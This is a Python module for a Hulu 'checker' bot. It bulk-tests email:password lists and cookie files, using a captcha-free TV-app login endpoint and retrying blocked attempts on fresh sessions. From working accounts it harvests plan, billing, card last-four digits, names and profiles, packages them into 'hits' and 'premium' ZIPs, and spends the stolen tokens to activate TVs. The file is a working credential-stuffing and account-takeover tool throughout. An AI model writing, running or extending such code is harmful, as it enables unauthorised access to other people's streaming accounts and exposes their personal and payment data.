"""Hulu checker + TV activation (requests-only, no browser).

Known from public client code + Hulu's own bundles +
anonymous probes (2026-12-13, no credentials used):
  - Living-room (TV app) login, no captcha field:
      POST auth.hulu.com/v2/livingroom/password/authenticate
      form {friendly_name:"!", serial_number:"!",
            user_email, password}
      -> {device_token, user_token} on success;
         dummy account -> 403 LOGIN_FORBIDDEN "We couldn't
         log you in. Please check your email and password"
         (real wrong-password verdict, no captcha demanded
         from this egress). Missing fields -> 400
         LOGIN_BAD_REQUEST code 2005.
  - Web login (MyDisney): POST auth.hulu.com/v4/web/
    password/authenticate {user_email, password,
    recaptcha_type, scenario} — recaptcha-shaped, used only
    as fallback classification, never solved.
  - Capture candidates with user_token Bearer / session
    cookies: home.hulu.com/v3/users/self,
    auth.hulu.com/v3/users/self, www.hulu.com/account
    (Next.js data), api.hulu.com user paths. Fields are
    deep-mapped; absent stays —, never invented. Premium
    is explicit (plan/subscription fields), never assumed.
  - TV activation: TV shows a short code, approver enters
    it at hulu.com/activate (auth.hulu.com/activate). No
    public approval endpoint found in the activate bundle;
    bot tries the device-activate candidates with the
    checked account's tokens/cookies and claims success
    only on an explicit success reply. Otherwise honest
    tv_not_proven + phone steps.
  - Session cookies: _hulu_session, _hulu_uid, _hulu_dt,
    _hulu_pid, guid, XSRF-TOKEN.
Credentials never via the free-proxy pool — direct egress
or CHECKER_PROXY. Passwords/tokens never printed or written
to results; mail:pass only in hit blocks of results/ZIP.
"""
from __future__ import annotations

import re

import streamcheck as sc

SERVICE = "Hulu"
EMOJI = "🟢"
CMD = "hulu"
TV_CMD = "hulutv"
BULK_CAP = sc.BULK_CAP
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.hulu.com"
AUTH = "https://auth.hulu.com"
LOGIN_URL = AUTH + "/v2/livingroom/password/authenticate"
WEB_LOGIN_URL = AUTH + "/v4/web/password/authenticate"
SESSION_COOKIE_NAMES = ("_hulu_session", "_hulu_uid", "_hulu_dt",
                        "_hulu_pid", "_hulu_pname", "guid",
                        "XSRF-TOKEN", "_h_csrf_id")
CAPTURE_URLS = (
    "https://home.hulu.com/v3/users/self",
    "https://auth.hulu.com/v3/users/self",
    "https://www.hulu.com/account",
)
TV_CANDIDATES = (
    ("POST", "https://auth.hulu.com/v1/device/activate"),
    ("POST", "https://home.hulu.com/v2/users/self/devices/activate"),
    ("POST", "https://auth.hulu.com/v2/device/activate"),
    ("POST", "https://www.hulu.com/account/activate"),
)

parse_hulu_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_hulu_cookies(data, filename=""):
    sessions = sc.parse_cookies(data, filename,
                                SESSION_COOKIE_NAMES,
                                anchor="_hulu_session")
    return [s for s in sessions
            if s.get("cookies", {}).get("_hulu_session")]


def extract_hulu_code(text):
    """TV activation code (6 alnum) or activate link."""
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"hulu\.com[^\\s]*[?&]code=([A-Za-z0-9\\-]{4,10})",
                  s, re.I)
    if m:
        return re.sub(r"[\\s\\-]+", "", m.group(1)).upper()
    if "hulu.com" in s.lower():
        return None
    compact = re.sub(r"[\\s\\-]+", "", s).upper()
    if 5 <= len(compact) <= 8 and compact.isalnum():
        return compact
    return None


def _session(cookies=None):
    return sc.make_session(BASE, BASE + "/account",
                           cookies=cookies,
                           cookie_domain=".hulu.com")


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


def build_capture(email, bodies, live_check=""):
    """Capture dict deep-mapped from whatever Hulu returned."""
    bodies = [b for b in (bodies or []) if isinstance(b, dict)]
    merged = {}
    for b in bodies:
        merged.update(b)

    def g(*keys):
        for b in bodies:
            v = sc.deep(b, keys)
            if v not in (None, ""):
                return v
        return None

    plan_raw = sc.scalar(g("plan_name", "planName", "plan",
                           "subscription_plan", "product_name",
                           "tier", "package_name"))
    live_tv = g("live_tv", "has_live_tv", "liveTv",
                "is_live_tv_subscriber")
    no_ads = g("no_ads", "ad_free", "adFree", "commercial_free")
    sub_status = sc.scalar(g("subscription_status",
                             "subscriptionStatus", "status"))
    is_sub = g("is_subscriber", "isSubscriber", "subscribed",
               "has_subscription", "entitled")
    expiry = sc.fmt_date(g("next_billing_date", "nextBillingDate",
                           "expiry", "expiration_date",
                           "current_period_end", "renewal_date",
                           "paid_through"))
    if plan_raw:
        plan = str(plan_raw)
    elif live_tv:
        plan = "Hulu + Live TV"
    elif is_sub:
        plan = "Hulu (No Ads)" if no_ads else "Hulu"
    elif bodies:
        plan = "Free / no subscription"
    else:
        plan = None
    premium = bool(plan and plan != "Free / no subscription"
                   and (is_sub or plan_raw or live_tv))
    profiles = g("profiles", "profile_list")
    profile_names = None
    if isinstance(profiles, list) and profiles:
        names = [str(p.get("name") or p.get("profile_name"))
                 for p in profiles if isinstance(p, dict)
                 and (p.get("name") or p.get("profile_name"))]
        profile_names = ", ".join(names) if names else None
    devices = g("devices", "activated_devices", "device_list")
    cap = {
        "membership": ("Premium" if premium else
                       "Free" if plan else None),
        "plan": plan,
        "plan_id": sc.scalar(g("plan_id", "planId", "sku",
                               "product_id")),
        "plan_period": sc.scalar(g("billing_period",
                                   "plan_period", "period")),
        "subscription_status": sub_status or
            ("Active" if premium else
             "No subscription" if plan else None),
        "is_premium": premium if plan else None,
        "plan_active": bool(premium) if plan else None,
        "live_tv": bool(live_tv) if live_tv is not None else None,
        "no_ads": bool(no_ads) if no_ads is not None else None,
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": sc.days_left(expiry),
        "auto_renew": g("auto_renew", "autoRenew"),
        "cancelled": g("cancelled", "is_cancelled",
                       "scheduled_for_cancellation"),
        "trial": g("is_trial", "trial", "free_trial"),
        "price": sc.scalar(g("price", "amount", "plan_price")),
        "currency": sc.scalar(g("currency")),
        "addons": sc.scalar(g("addons", "add_ons",
                              "entitlements")),
        "payment_method": sc.scalar(g(
            "payment_method", "paymentMethod", "billing_method")),
        "payment_brand": sc.scalar(g("card_brand", "brand",
                                     "card_type")),
        "payment_last4": sc.scalar(g("last4", "last_four",
                                     "card_last4")),
        "billed_via": sc.scalar(g("billed_via", "billing_source",
                                  "partner", "provider")),
        "name": sc.scalar(g("name", "full_name", "display_name",
                            "displayName")),
        "first_name": sc.scalar(g("first_name", "firstName")),
        "last_name": sc.scalar(g("last_name", "lastName")),
        "email_masked": sc.mask_email(
            sc.scalar(g("email", "user_email")) or email),
        "country": sc.scalar(g("country", "country_code",
                               "home_country")) or
            ("US region (account country not exposed)"
             if bodies else None),
        "language": sc.scalar(g("language", "locale")),
        "member_since": sc.fmt_date(g(
            "member_since", "created_at", "createdAt",
            "registration_date", "signup_date")),
        "profiles_count": (len(profiles)
                           if isinstance(profiles, list)
                           else sc.scalar(g("profiles_count"))),
        "profile_names": profile_names,
        "devices_count": (len(devices)
                          if isinstance(devices, list)
                          else sc.scalar(g("devices_count"))),
        "account_id": sc.scalar(g("user_id", "userId", "uid",
                                  "id", "account_id")),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    if isinstance(cap["payment_last4"], (int, float)):
        cap["payment_last4"] = str(int(cap["payment_last4"]))[-4:]
    elif cap["payment_last4"]:
        digits = re.sub(r"\D", "", str(cap["payment_last4"]))
        cap["payment_last4"] = digits[-4:] if digits else None
    return cap


def _fetch_capture(s, token):
    bodies, notes = [], []
    headers = {}
    if token:
        headers["Authorization"] = "Bearer %s" % token
    for url in CAPTURE_URLS:
        try:
            resp = sc.request(s, "get", url, headers=headers)
        except Exception as exc:
            notes.append("%s %s" % (url.split("/")[2],
                                    type(exc).__name__))
            continue
        body = sc.resp_json(resp)
        notes.append("%s HTTP %s" % (url.split("/")[2],
                                     resp.status_code))
        if body:
            bodies.append(body)
        elif resp.status_code == 200 and resp.text:
            # Next.js account page: pull embedded JSON blobs
            for m in re.finditer(
                    r'"(?:plan|subscription|user|profile)'
                    r'[^"]*"\s*:\s*(\{[^}]{0,2000}\})',
                    resp.text):
                try:
                    import json as _json
                    bodies.append(_json.loads(m.group(1)))
                except Exception:
                    pass
    return bodies, "; ".join(notes)


def check_hulu_account(email, password, session=None,
                       _geo_retries=2):
    s = session or _session()
    try:
        resp = sc.request(s, "post", LOGIN_URL, data={
            "friendly_name": "!", "serial_number": "!",
            "user_email": email, "password": password})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Hulu login %s — password NOT tested."
                     % type(exc).__name__, email)
    body = sc.resp_json(resp)
    text = resp.text or ""
    err = (body.get("error") or {}) if isinstance(body, dict) \
        else {}
    err_name = str(err.get("name") or "")
    if resp.status_code in (200, 201) and \
            (body.get("user_token") or body.get("device_token")):
        token = body.get("user_token") or body.get("device_token")
        bodies, notes = _fetch_capture(s, token)
        if body.get("user") or body.get("profile"):
            bodies.insert(0, body)
        cap = build_capture(
            email, bodies,
            live_check="livingroom login ok; capture: %s" % notes)
        cap["login_route"] = "livingroom (TV app)"
        cap["session_cookies"] = ", ".join(
            sorted(sc.session_cookies(s))) or None
        return {"alive": True, "verdict": "alive",
                "detail": "Hulu login ok (livingroom).",
                "email": email, "capture": cap,
                "token": {"user_token": body.get("user_token"),
                          "device_token": body.get("device_token"),
                          "cookies": sc.session_cookies(s)}}
    classified = sc.classify_error(SERVICE, resp.status_code, text)
    if classified:
        # GEO_BLOCKED = anonymous-proxy flag on this exit;
        # password was NOT tested, and some exits pass —
        # retry on a fresh session before giving up.
        if classified[0] == "geo_blocked" and _geo_retries > 0 \
                and session is None:
            return check_hulu_account(
                email, password, _geo_retries=_geo_retries - 1)
        return _fail(classified[0], classified[1], email)
    if err_name == "LOGIN_FORBIDDEN" or \
            "check your email and password" in text.lower():
        return _fail("wrong_password",
                     "Hulu LOGIN_FORBIDDEN — email/password "
                     "rejected.", email)
    if "twofa" in text.lower() or "mfa" in text.lower() or \
            "verification code" in text.lower():
        return _fail("login_rejected",
                     "Hulu asked for a verification code "
                     "(MyDisney MFA) — password may be right; "
                     "finish on hulu.com once.", email)
    return _fail("login_rejected",
                 "Hulu login HTTP %s %s — not proven wrong "
                 "password." % (resp.status_code, err_name),
                 email)


def check_hulu_cookies(cookies, source_name=""):
    s = _session(cookies=cookies)
    bodies, notes = _fetch_capture(s, None)
    alive = any(
        sc.deep(b, ("user_id", "uid", "email", "plan",
                    "subscription", "is_subscriber"))
        for b in bodies)
    if not alive:
        return _fail("session_expired",
                     "Hulu cookie session not recognised "
                     "(%s)." % notes)
    cap = build_capture(None, bodies,
                        live_check="cookie session; %s" % notes)
    cap["login_route"] = "cookie file"
    return {"alive": True, "verdict": "alive",
            "detail": "Hulu cookie session alive.",
            "email": None, "capture": cap,
            "token": {"cookies": cookies}}


def try_hulu_tv_login(code, accounts, session_factory=None):
    """Approve TV code; success only on explicit Hulu success."""
    code = extract_hulu_code(code) or re.sub(
        r"[\s\-]+", "", str(code or "")).upper()
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "detail": "0 checked accounts loaded.",
                "tried": 0, "account": None}
    ordered = sorted(accounts, key=sc.account_strength,
                     reverse=True)[:MAX_ACCOUNTS_PER_CODE]
    shapes = []
    for acc in ordered:
        token = (acc or {}).get("token") or {}
        s = (session_factory() if session_factory
             else _session(cookies=token.get("cookies")))
        headers = {}
        if token.get("user_token"):
            headers["Authorization"] = \
                "Bearer %s" % token["user_token"]
        for method, url in TV_CANDIDATES:
            try:
                resp = sc.request(
                    s, method.lower(), url, headers=headers,
                    data={"code": code,
                          "activation_code": code,
                          "device_code": code})
            except Exception as exc:
                shapes.append("%s %s" % (url.split("/")[2],
                                         type(exc).__name__))
                continue
            body = sc.resp_json(resp)
            shapes.append("%s HTTP %s keys=%s" % (
                url.split("/")[2], resp.status_code,
                ",".join(sorted(body)[:6]) or "-"))
            if resp.status_code in (200, 201, 204) and \
                    (body.get("success") is True
                     or str(body.get("status", "")).lower()
                     in ("ok", "success", "activated")):
                return {"ok": True, "verdict": "activated",
                        "detail": "Hulu explicitly approved "
                                  "the TV code.",
                        "tried": len(ordered), "account": acc}
            classified = sc.classify_error(
                SERVICE, resp.status_code, resp.text or "")
            if classified and classified[0] in STOP_VERDICTS:
                return {"ok": False, "verdict": classified[0],
                        "detail": classified[1],
                        "tried": len(ordered), "account": acc}
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": ("No proven bot-approval endpoint yet "
                       "(%s). Finish on your phone: "
                       "hulu.com/activate signed in to the "
                       "checked account, enter the TV code."
                       % "; ".join(shapes[:4])),
            "tried": len(ordered), "account": ordered[0]}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan ID", "plan_id"), ("Plan period", "plan_period"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Live TV", "live_tv"), ("No Ads", "no_ads"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"),
    ("Cancelled", "cancelled"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Add-ons", "addons"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Billed via", "billed_via"),
    ("Name", "name"), ("First name", "first_name"),
    ("Last name", "last_name"), ("Email", "email_masked"),
    ("Country", "country"), ("Language", "language"),
    ("Member since", "member_since"),
    ("Profiles", "profiles_count"),
    ("Profile names", "profile_names"),
    ("Devices", "devices_count"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Session cookies", "session_cookies"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"plan_id", "plan_period", "expiry",
            "next_payment_date", "days_left", "auto_renew", "on_hold",
            "cancelled", "trial", "price", "currency",
            "addons", "payment_method", "payment_brand",
            "payment_last4", "billed_via"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_id", "plan_period",
      "subscription_status", "is_premium", "plan_active",
      "live_tv", "no_ads", "expiry", "next_payment_date",
      "days_left", "auto_renew", "cancelled", "trial",
      "price", "currency", "addons")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_brand", "payment_last4",
      "billed_via")),
    ("Account", "user", "👤",
     ("name", "first_name", "last_name", "email_masked",
      "country", "language", "member_since", "profiles_count",
      "profile_names", "devices_count", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "session_cookies", "live_check",
      "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_hulu_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_hulu_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_hulu_progress(done, total, hits=0, premium=0, free=0,
                         failed=0, stage="checking", skipped=0, elapsed_s=None, last_hits=None, bad=None, errors=None,
                                  on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_hulu_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, TV_CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
